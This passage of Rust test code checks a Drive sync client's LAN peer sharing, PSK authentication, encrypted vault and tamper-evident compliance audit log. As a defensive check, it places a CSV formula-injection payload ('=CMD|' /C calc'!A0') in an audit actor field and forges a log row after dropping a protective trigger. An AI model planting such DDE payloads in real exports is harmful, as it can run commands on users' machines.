    ro.capabilities = Some(FileCapabilities::read_only());
    drive.seed_file(ro, b"SOC2-2026".to_vec());

    // 2. Peer A syncs from Drive HTTP, encrypts a vault file, and serves FastCDC chunks on LAN.
    let root_a = tmp.path().join("peer_a");
    let db_a = root_a.join(".gdrive-sync.db");
    let mut client_a = DiskSyncClient::open(
        &root_a,
        &db_a,
        fast_http(&drive.base_url())?,
        SyncPlanConfig::default(),
    )?;
    client_a.db_mut().set_account_id("peer-a@corp.example")?;
    client_a.sync_once()?;

    // Trigger ACL denial on Peer A's read-only Shared Drive.
    fs::write(
        root_a.join("Shared Drives/AuditVault/Compliance.pdf"),
        b"tamper",
    )?;
    client_a.sync_once()?;

    // Encrypt vault file on Peer A and record `vault_encrypt`.
    let (vault, _) = EncryptedVault::init_new(
        "My Drive/Secrets",
        "pass-250-e2e",
        &VaultInitOptions {
            kdf_iterations: 1_000,
            ..VaultInitOptions::default()
        },
    )?;
    vault.encrypt_bytes_audited(
        client_a.db_mut(),
        "peer-a@corp.example",
        "My Drive/Secrets/token.key",
        b"PRIVATE_SIGNING_KEY_2026",
    )?;

    // Index ReleaseBundle.tar into Peer A's FastCDC store and start authenticated LAN server.
    let cas_a = root_a.join(".gdrive-cas");
    let cdc_cfg = FastCdcConfig::compact();
    let release_bytes = fs::read(root_a.join("My Drive/ReleaseBundle.tar"))?;
    index_file_for_lan_serve(&cas_a, cdc_cfg, "f_release", &release_bytes)?;
    let lan_srv = LanSyncServer::start(
        &cas_a,
        cdc_cfg,
        LanPeerConfig::loopback("peer-a", "corp-lan-250", "corp-psk-250"),
    )?;

    // 3. Peer B pulls ReleaseBundle.tar over authenticated loopback TCP with 0 Drive WAN bytes!
    let root_b = tmp.path().join("peer_b");
    fs::create_dir_all(&root_b)?;
    let mut store_b = CdcChunkStore::open(&root_b.join(".gdrive-cas"), cdc_cfg)?;
    let mut db_b = SyncDb::open(&root_b.join(".gdrive-sync.db"))?;
    let lan_cli = LanSyncClient::new("peer-b", "corp-lan-250", "corp-psk-250", 10)?;
    let out_b = root_b.join("ReleaseBundle.tar");
    let audit_ctx = LanPullAuditContext {
        actor: "=CMD|' /C calc'!A0", // adversarial CSV formula actor!
        logical_path: "My Drive/ReleaseBundle.tar",
    };
    let pulled = lan_cli.pull_file_by_id_audited(
        lan_srv.addr(),
        &mut store_b,
        &mut db_b,
        "f_release",
        &audit_ctx,
        Some(&out_b),
    )?;

    // 4. Rogue Peer C with wrong PSK is rejected!
    let rogue_cli = LanSyncClient::new("peer-c", "corp-lan-250", "wrong-psk", 5)?;
    let mut store_c = CdcChunkStore::open(&tmp.path().join("cas_c"), cdc_cfg)?;
    let rogue_rejected = matches!(
        rogue_cli.pull_file_by_id(lan_srv.addr(), &mut store_c, "f_release", None),
        Err(GDriveError::Auth { .. })
    );
    lan_srv.shutdown();

    // 5. Verify both peers' compliance chains + CSV formula-injection safety + post-tamper failure!
    let chain_a = client_a.db().verify_compliance_audit_chain(None)?;
    let chain_b = db_b.verify_compliance_audit_chain(None)?;
    let csv_b =
        db_b.export_compliance_audit(&AuditQueryFilter::default(), AuditExportFormat::Csv)?;
    let csv_safe = csv_b.contains("\"'=CMD|") && !csv_b.contains(",=CMD|");

    drop(db_b);
    let raw_b = Connection::open(root_b.join(".gdrive-sync.db"))?;
    raw_b.execute_batch("DROP TRIGGER trg_compliance_audit_no_update;")?;
    raw_b.execute(
        "UPDATE compliance_audit_log SET path = 'forged.tar' WHERE seq = 1",
        [],
    )?;
    let chain_b_tampered =
        SyncDb::open(&root_b.join(".gdrive-sync.db"))?.verify_compliance_audit_chain(None)?;

    let ok = pulled.report.fully_reconstructed
        && pulled.report.drive_api_bytes_downloaded == 0
        && pulled.report.wan_offload_bps == 10_000
        && fs::read(&out_b)? == artifact
        && rogue_rejected
        && chain_a.valid
        && chain_a.total_entries >= 4
        && chain_b.valid
        && chain_b.total_entries == 1
        && csv_safe
        && !chain_b_tampered.valid;
    Ok((
        ok,
        format!(
            "Pass 11 capstone E2E verified: LAN pull 100% WAN offload (0 Drive bytes), rogue rejected, Peer A ({} entries) & Peer B chains valid, CSV formula-safe, tamper detected",
            chain_a.total_entries
        ),
    ))
}
